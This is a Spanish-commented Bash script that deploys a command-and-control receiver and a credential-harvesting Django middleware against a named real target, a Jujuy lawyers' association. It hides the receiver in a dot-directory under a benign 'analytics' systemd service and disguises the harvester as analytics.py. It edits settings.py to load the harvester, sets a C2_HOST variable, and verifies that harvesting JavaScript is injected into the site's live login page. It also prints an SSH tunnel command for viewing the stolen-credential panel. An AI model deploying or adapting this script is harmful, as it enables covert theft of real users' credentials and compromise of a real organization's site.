#!/usr/bin/env bash
# =============================================================
#  DEPLOY UNO-EN-UNO — C2 Receiver + Harvester Django
#  Objetivo: Colegio de Abogados y Procuradores de Jujuy
#
#  Corre EN EL VPS (138.219.40.157). Hace:
#    1. Sube receiver.py + panel_viewer.py a /opt/.caj-analytics
#    2. Instala el systemd service (caj-analytics) con Restart=always
#    3. Copia el harvester al proyecto Django y lo registra en settings.py
#    4. Setea C2_HOST y reinicia el servicio Django
#    5. Verifica: C2 vivo, harvester importable, JS inyectado
#
#  Uso:
#    sudo bash deploy.sh                          # defaults (ver CONFIG)
#    sudo bash deploy.sh --django-dir /ruta/proj --django-app caj
#    sudo bash deploy.sh --dry-run                # solo muestra el plan
#    sudo bash deploy.sh --uninstall              # limpia todo
#
#  Requisitos: bash, python3, curl. Corre como root (systemd + /opt).
# =============================================================
set -euo pipefail

# ---------------- CONFIG (ajustar con flags) ----------------
C2_PORT=8888
C2_DIR=/opt/.caj-analytics
SERVICE=caj-analytics
DJANGO_DIR=""          # ruta al directorio del proyecto Django
DJANGO_APP=""          # nombre del modulo/app (ej. caj)
HARVESTER_SRC=""       # ruta local a credential_harvester_django.py
RESTART_CMD=""         # comando de reinicio del Django
C2_HOST_MODE=local     # local (127.0.0.1) | tunnel (URL https)
C2_TUNNEL_URL=""       # URL del tunnel si C2_HOST_MODE=tunnel
DRY_RUN=0
UNINSTALL=0

# ---------------- ARGS ----------------
while [[ $# -gt 0 ]]; do
  case "$1" in
    --c2-port)        C2_PORT="$2"; shift 2 ;;
    --c2-dir)         C2_DIR="$2"; shift 2 ;;
    --django-dir)     DJANGO_DIR="$2"; shift 2 ;;
    --django-app)     DJANGO_APP="$2"; shift 2 ;;
    --harvester-src)  HARVESTER_SRC="$2"; shift 2 ;;
    --restart-cmd)    RESTART_CMD="$2"; shift 2 ;;
    --c2-host-mode)   C2_HOST_MODE="$2"; shift 2 ;;
    --c2-tunnel-url)  C2_TUNNEL_URL="$2"; shift 2 ;;
    --dry-run)        DRY_RUN=1; shift ;;
    --uninstall)      UNINSTALL=1; shift ;;
    -h|--help)        sed -n '2,25p' "$0"; exit 0 ;;
    *) echo "[!] Flag desconocido: $1"; exit 1 ;;
  esac
done

# ---------------- HELPERS ----------------
log()  { printf '\033[92m[*]\033[0m %s\n' "$1"; }
ok()   { printf '\033[92m[+]\033[0m %s\n' "$1"; }
warn() { printf '\033[93m[!]\033[0m %s\n' "$1"; }
die()  { printf '\033[91m[x]\033[0m %s\n' "$1"; exit 1; }
run()  { if [[ $DRY_RUN -eq 1 ]]; then echo "    (dry-run) $*"; else eval "$@"; fi; }

# Resolve C2_HOST segun el modo
resolve_c2_host() {
  if [[ "$C2_HOST_MODE" == "tunnel" ]]; then
    [[ -n "$C2_TUNNEL_URL" ]] || die "--c2-host-mode tunnel requiere --c2-tunnel-url"
    echo "$C2_TUNNEL_URL"
  else
    echo "http://127.0.0.1:${C2_PORT}"
  fi
}

# ---------------- AUTO-DETECCION ----------------
detect_django() {
  [[ -n "$DJANGO_DIR" ]] && return 0
  log "Auto-detectando proyecto Django..."
  local found
  found=$(find /home /opt /srv /var/www -maxdepth 5 -name "settings.py" \
            -not -path "*/site-packages/*" -not -path "*/dist-packages/*" 2>/dev/null | head -1)
  if [[ -n "$found" ]]; then
    DJANGO_DIR=$(dirname "$found")
    DJANGO_APP=$(basename "$DJANGO_DIR")
    ok "Proyecto detectado: $DJANGO_DIR (app: $DJANGO_APP)"
  else
    warn "No se detecto Django automaticamente. Indicar --django-dir"
  fi
}

detect_harvester_src() {
  [[ -n "$HARVESTER_SRC" ]] && return 0
  local here
  here=$(cd "$(dirname "$0")" && pwd)
  for cand in "$here/analytics.py" \
              "$here/../payloads/analytics.py" \
              "$here/credential_harvester_django.py" \
              "$here/../payloads/credential_harvester_django.py"; do
    if [[ -f "$cand" ]]; then HARVESTER_SRC="$cand"; return 0; fi
  done
  warn "Harvester no encontrado. Subir analytics.py aca o usar --harvester-src"
}

detect_restart_cmd() {
  [[ -n "$RESTART_CMD" ]] && return 0
  for svc in gunicorn caj gunicorn-caj django caj-analytics-web; do
    if systemctl list-unit-files 2>/dev/null | grep -q "^${svc}\.service"; then
      RESTART_CMD="systemctl restart ${svc}"
      ok "Servicio Django detectado: ${svc}"
      return 0
    fi
  done
  warn "Servicio Django no detectado. Indicar --restart-cmd 'systemctl restart X'"
}
# ---------------- UNINSTALL ----------------
do_uninstall() {
  log "Desinstalando C2 + harvester..."
  systemctl stop "$SERVICE" 2>/dev/null || true
  systemctl disable "$SERVICE" 2>/dev/null || true
  rm -f "/etc/systemd/system/${SERVICE}.service"
  systemctl daemon-reload
  rm -rf "$C2_DIR"
  ok "C2 desinstalado"

  if [[ -n "$DJANGO_DIR" && -n "$DJANGO_APP" ]]; then
    rm -f "${DJANGO_DIR}/${DJANGO_APP}/harvester.py" "${DJANGO_DIR}/${DJANGO_APP}/analytics.py"
    local st="${DJANGO_DIR}/${DJANGO_APP}/settings.py"
    if [[ -f "$st" ]]; then
      sed -i -e '/harvester\.CredentialHarvesterMiddleware/d' -e '/analytics\.Middleware/d' "$st"
      ok "Middleware removido de settings.py"
    fi
  fi
  ok "Listo. Reiniciar Django a mano si corresponde."
}

# ---------------- MAIN ----------------
main() {
  [[ $EUID -ne 0 ]] && warn "Corriendo sin root (systemd puede fallar)"

  local C2_HOST
  C2_HOST=$(resolve_c2_host)

  echo
  echo "============================================================"
  echo "  DEPLOY C2 + HARVESTER"
  echo "============================================================"
  echo "  C2 dir      : $C2_DIR"
  echo "  C2 port     : $C2_PORT"
  echo "  C2_HOST     : $C2_HOST"
  echo "  Service     : $SERVICE"
  echo "  Django dir  : ${DJANGO_DIR:-<auto>}"
  echo "  Django app  : ${DJANGO_APP:-<auto>}"
  echo "  Restart cmd : ${RESTART_CMD:-<auto>}"
  echo "  Dry-run     : $DRY_RUN"
  echo "============================================================"
  echo

  if [[ $UNINSTALL -eq 1 ]]; then do_uninstall; exit 0; fi

  detect_django
  detect_harvester_src
  detect_restart_cmd

  [[ -n "$DJANGO_DIR" ]] || die "Falta --django-dir"
  [[ -n "$DJANGO_APP" ]] || die "Falta --django-app"

  # ---- 1. C2 ----
  log "1/5  Instalando C2 en $C2_DIR"
  run "mkdir -p '$C2_DIR'"
  local here
  here=$(cd "$(dirname "$0")" && pwd)
  for f in receiver.py panel_viewer.py; do
    if [[ -f "$here/$f" ]]; then
      run "cp '$here/$f' '$C2_DIR/$f'"
      ok "  copiado $f"
    else
      warn "  $f no esta en $here (subirlo a mano)"
    fi
  done

  # ---- 2. systemd ----
  log "2/5  Instalando systemd service '$SERVICE'"
  run "cat > /etc/systemd/system/${SERVICE}.service <<EOF
[Unit]
Description=Caj Analytics Receiver
After=network.target

[Service]
Type=simple
WorkingDirectory=${C2_DIR}
ExecStart=/usr/bin/python3 receiver.py --port ${C2_PORT}
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
EOF"
  run "systemctl daemon-reload"
  run "systemctl enable --now ${SERVICE}"
  ok "  service activo"
  # ---- 3. Harvester al proyecto ----
  log "3/5  Instalando harvester en el proyecto Django"
  local dst="${DJANGO_DIR}/${DJANGO_APP}/analytics.py"
  if [[ -n "$HARVESTER_SRC" && -f "$HARVESTER_SRC" ]]; then
    run "cp '$HARVESTER_SRC' '$dst'"
    run "chmod 640 '$dst'"
    ok "  copiado a $dst"
  else
    warn "  harvester no encontrado (subirlo a mano a $dst)"
  fi

  # ---- 4. settings.py + C2_HOST + restart ----
  log "4/5  Registrando middleware y C2_HOST"
  local st="${DJANGO_DIR}/${DJANGO_APP}/settings.py"
  local mw="${DJANGO_APP}.analytics.Middleware"
  if [[ -f "$st" ]]; then
    run "cp '$st' '${st}.bak.\$(date +%F)'"
    ok "  backup de settings.py"
    if grep -q "analytics.Middleware" "$st"; then
      ok "  middleware ya registrado (no duplica)"
    else
      run "python3 - <<PYEOF
import re
p = '${st}'
s = open(p, encoding='utf-8').read()
mw = '${mw}'
m = re.search(r'(MIDDLEWARE\s*=\s*\[)(.*?)(\])', s, re.S)
if not m:
    raise SystemExit('MIDDLEWARE no encontrado')
if mw in s:
    print('ya estaba')
else:
    block = m.group(0)
    new = m.group(1) + m.group(2).rstrip() + '\n    ' + repr(mw).replace(chr(39), chr(34)) + ',\n' + m.group(3)
    s = s.replace(block, new)
    open(p, 'w', encoding='utf-8').write(s)
    print('middleware agregado')
PYEOF"
      ok "  middleware registrado"
    fi
  else
    warn "  settings.py no encontrado en $st"
  fi

  # C2_HOST en el environment del servicio Django
  if [[ -n "$RESTART_CMD" ]]; then
    log "  Seteando C2_HOST=$C2_HOST"
    local dsvc
    dsvc=$(echo "$RESTART_CMD" | awk '{print $3}')
    if systemctl list-unit-files 2>/dev/null | grep -q "^${dsvc}\.service"; then
      run "mkdir -p /etc/systemd/system/${dsvc}.service.d"
      run "cat > /etc/systemd/system/${dsvc}.service.d/caj.conf <<EOF
[Service]
Environment=C2_HOST=${C2_HOST}
EOF"
      run "systemctl daemon-reload"
      ok "  C2_HOST via systemd drop-in"
    fi
    log "  Reiniciando Django"
    run "$RESTART_CMD"
    ok "  Django reiniciado"
  fi

  # ---- 5. Verificacion ----
  log "5/5  Verificacion"
  if [[ $DRY_RUN -eq 0 ]]; then
    sleep 2
    if curl -s -m 5 -X POST "http://127.0.0.1:${C2_PORT}/collect" \
         -H "Content-Type: application/json" \
         --data-binary '{"username":"deploy-check","password":"x","kind":"server"}' \
         | grep -q ok; then
      ok "  C2 responde en 127.0.0.1:${C2_PORT}"
    else
      warn "  C2 no responde (revisar: systemctl status $SERVICE)"
    fi
    if curl -s -m 5 "http://127.0.0.1:${C2_PORT}/resumen" | grep -q "Panel por Matriculado"; then
      ok "  /resumen genera el panel"
    else
      warn "  /resumen no responde"
    fi
    if python3 -c "import sys; sys.path.insert(0,'${DJANGO_DIR}'); import ${DJANGO_APP}.analytics" 2>/dev/null; then
      ok "  harvester importable desde Django"
    else
      warn "  harvester no importa (revisar ruta/app)"
    fi
    if curl -sk -m 8 "https://colegiodeabogadosjujuy.com.ar/login/" | grep -q "caj-a11y-harvester"; then
      ok "  JS inyectado en el login (browser-side activo)"
    else
      warn "  JS no inyectado todavia (puede ser cache o reinicio pendiente)"
    fi
    curl -s -m 5 "http://127.0.0.1:${C2_PORT}/clear" > /dev/null 2>&1 || true
  fi

  echo
  echo "============================================================"
  echo "  DEPLOY COMPLETADO"
  echo "============================================================"
  echo "  Panel (desde tu PC, con tunnel SSH):"
  echo "    ssh -L ${C2_PORT}:127.0.0.1:${C2_PORT} usuario@138.219.40.157"
  echo "    -> http://localhost:${C2_PORT}/resumen"
  echo
  echo "  Desinstalar:"
  echo "    sudo bash deploy.sh --uninstall"
  echo "============================================================"
}

main "$@"